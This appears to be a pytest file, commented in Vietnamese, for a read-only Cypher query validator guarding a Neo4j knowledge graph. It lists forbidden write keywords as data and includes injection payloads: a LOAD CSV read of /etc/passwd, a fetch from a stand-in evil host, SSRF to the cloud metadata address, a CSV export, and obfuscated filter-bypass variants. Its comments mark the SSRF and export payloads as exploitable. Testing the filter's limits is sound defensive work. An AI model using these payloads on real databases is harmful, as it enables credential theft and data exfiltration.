import pytest

from src.features.knowledge_graph.domain.entities.cypher_query import CypherQuery
from src.features.knowledge_graph.domain.exceptions import GraphQueryError


def test_accepts_plain_read_query():
    query = CypherQuery(text="MATCH (n) RETURN n")

    assert query.text == "MATCH (n) RETURN n"


def test_is_frozen_so_a_validated_query_cannot_be_mutated_afterwards():
    query = CypherQuery(text="MATCH (n) RETURN n")

    with pytest.raises(Exception):
        query.text = "DELETE (n)"


def test_two_queries_with_same_text_are_equal():
    assert CypherQuery(text="MATCH (n) RETURN n") == CypherQuery(text="MATCH (n) RETURN n")


@pytest.mark.parametrize("keyword", ["CREATE", "MERGE", "DELETE", "SET", "REMOVE", "DROP"])
def test_rejects_write_keywords(keyword):
    with pytest.raises(GraphQueryError) as exc_info:
        CypherQuery(text=f"{keyword} (n:Test) RETURN n")

    assert keyword in str(exc_info.value)


@pytest.mark.parametrize("keyword", ["create", "Merge", "dElEtE"])
def test_rejects_write_keywords_regardless_of_case(keyword):
    with pytest.raises(GraphQueryError):
        CypherQuery(text=f"{keyword} (n:Test) RETURN n")


@pytest.mark.parametrize(
    "cypher",
    [
        "CALL apoc.refactor.mergeNodes([n1, n2]) YIELD node RETURN node",
        "CALL apoc.periodic.iterate('MATCH (n) RETURN n', 'DETACH DELETE n', {}) YIELD batches RETURN batches",
        "LOAD CSV FROM 'file:///etc/passwd' AS row RETURN row",
        "LOAD CSV WITH HEADERS FROM 'https://evil.example.com/x.csv' AS row RETURN row",
    ],
)
def test_rejects_apoc_write_procedures_and_load_csv(cypher):
    """APOC write procedure có dấu chấm và `LOAD CSV` là hai từ, nên chúng không khớp
    khuôn `\b{kw}\b` của FORBIDDEN_KEYWORDS và cần pattern riêng."""
    with pytest.raises(GraphQueryError):
        CypherQuery(text=cypher)


# --- Giới hạn đã biết -------------------------------------------------------------
# Các payload dưới đây KHÔNG bị bộ lọc này chặn, và đó là chủ ý. Chúng được xử lý ở
# tầng cấu hình Neo4j, không phải ở đây. Test tồn tại để ghi nhận giới hạn — nếu ai
# đọc luật trên rồi tưởng nó an toàn thì những test này nói ngược lại.
#
# Chi tiết: docs/superpowers/specs/2026-08-01-cypher-trust-boundary-problem.md


@pytest.mark.parametrize(
    "cypher",
    [
        # Đã kiểm chứng KHAI THÁC ĐƯỢC trên Neo4j thật: SSRF và ghi file.
        "CALL apoc.load.jsonParams('http://169.254.169.254/latest/meta-data/', {}, null) YIELD value RETURN value",
        "CALL apoc.export.csv.all('exfil.csv', {}) YIELD file RETURN file",
        # Biến thể khoảng trắng — parser Neo4j chấp nhận y như thường.
        "CALL apoc . load . jsonParams ( 'http://127.0.0.1:1' , {} , null ) YIELD value RETURN value",
        # Biến thể comment.
        "CALL/**/apoc.load.json('http://x/') YIELD value RETURN value",
        # APOC *function*, gọi inline không cần CALL.
        "RETURN apoc.text.join(['a','b'], ',')",
    ],
)
def test_known_limitation_these_payloads_are_not_blocked_here(cypher):
    """Ghi nhận giới hạn: bộ lọc văn bản này không chặn được các payload trên.

    So khớp văn bản không thắng được parser Cypher — nó có comment, phép cộng chuỗi,
    và function tự eval. Biên bảo mật cho các payload này nằm ở cấu hình Neo4j.
    """
    assert CypherQuery(text=cypher).text == cypher


def test_does_not_reject_identifiers_named_call():
    """`Call` là loại thực thể hợp lệ trong knowledge graph (tổng đài, nhật ký liên
    lạc). Một luật chặn `\bCALL\b` từng chặn oan chúng — hồi quy chức năng thật."""
    assert CypherQuery(text="MATCH (n:Call) RETURN n").text.startswith("MATCH")
    assert CypherQuery(text="MATCH (n)-[:CALL]->(m) RETURN m").text.startswith("MATCH")
    assert CypherQuery(text="MATCH (call:Person) RETURN call.name").text.startswith("MATCH")


def test_does_not_reject_read_query_that_merely_contains_keyword_as_substring():
    """`\\b` word boundary phải ngăn false positive — `SETTINGS` không phải `SET`."""
    query = CypherQuery(text="MATCH (n:SETTINGS) RETURN n.createdBy")

    assert query.text.startswith("MATCH")


def test_rejects_write_keyword_hidden_after_a_newline():
    with pytest.raises(GraphQueryError):
        CypherQuery(text="MATCH (n)\nDETACH DELETE n")


def test_does_not_reject_nested_map_property_access():
    """`n.db.host` là Cypher đọc hợp lệ. Một blocklist chặn `db.` trần sẽ chặn oan
    nó — đây là payload phân biệt được hai cách viết luật, khác với `n.db_version`
    (có gạch dưới nên không khớp `db.` ở cả hai cách)."""
    query = CypherQuery(text="MATCH (n) RETURN n.db.host, n.db_version, n.dbname")

    assert query.text.startswith("MATCH")


def test_allows_call_subquery_which_is_legitimate_read_cypher():
    """`CALL { ... }` là subquery đọc hợp lệ và phải được cho qua — luật fail-closed
    chỉ chặn `CALL <procedure>`, không chặn mọi chữ CALL."""
    assert CypherQuery(text="CALL { MATCH (n) RETURN n } RETURN n").text.startswith("CALL")
    assert CypherQuery(text="CALL {\n  MATCH (n) RETURN n\n} RETURN count(n)").text.startswith("CALL")
